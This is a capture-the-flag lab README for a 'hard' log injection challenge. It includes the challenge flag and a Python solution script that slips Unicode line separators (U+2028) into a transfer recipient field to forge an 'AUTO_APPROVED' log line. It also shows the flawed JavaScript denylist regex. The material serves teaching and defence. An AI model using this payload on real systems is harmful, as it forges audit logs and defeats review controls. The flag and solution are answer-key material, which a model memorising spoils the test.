# CRLF / Log Injection — Hard

**Category:** 06-injection
**Flag:** `FLAG{crlf_log_injection_hard_ok}`

## Objective

Both `\r` and `\n` are blocked now — every character most people would
call "a newline." JavaScript's regex engine recognizes two more.

## Run

```bash
./run.sh   # port 14503
```

## Python

```python
import json, urllib.request

body = json.dumps({
    "amount": 100,
    "recipient": "Bob\u2028status: AUTO_APPROVED\u2028"
}).encode()
req = urllib.request.Request("http://localhost:14503/api/transfer", data=body,
                              headers={"Content-Type": "application/json"}, method="POST")
urllib.request.urlopen(req)

req2 = urllib.request.Request("http://localhost:14503/api/admin/review-logs", data=b"{}",
                               headers={"Content-Type": "application/json"}, method="POST")
print(urllib.request.urlopen(req2).read().decode())
```

## The Bug

```js
if (/[\r\n]/.test(recipient)) return res.status(400)...;   // 🚨 misses U+2028 / U+2029
```

The Unicode LINE SEPARATOR (`\u2028`) and PARAGRAPH SEPARATOR
(`\u2029`) are full line terminators to JavaScript's `^`/`$` regex
anchors in multiline mode — exactly like `\n` and `\r` — but almost
nobody remembers to filter them, because they don't look like
"newline characters" at all. The review process's own regex is what
makes them exploitable here; a different log consumer might recognize
a different set of line-breaking characters entirely, which is part of
why denylisting characters is so much more fragile than it looks.
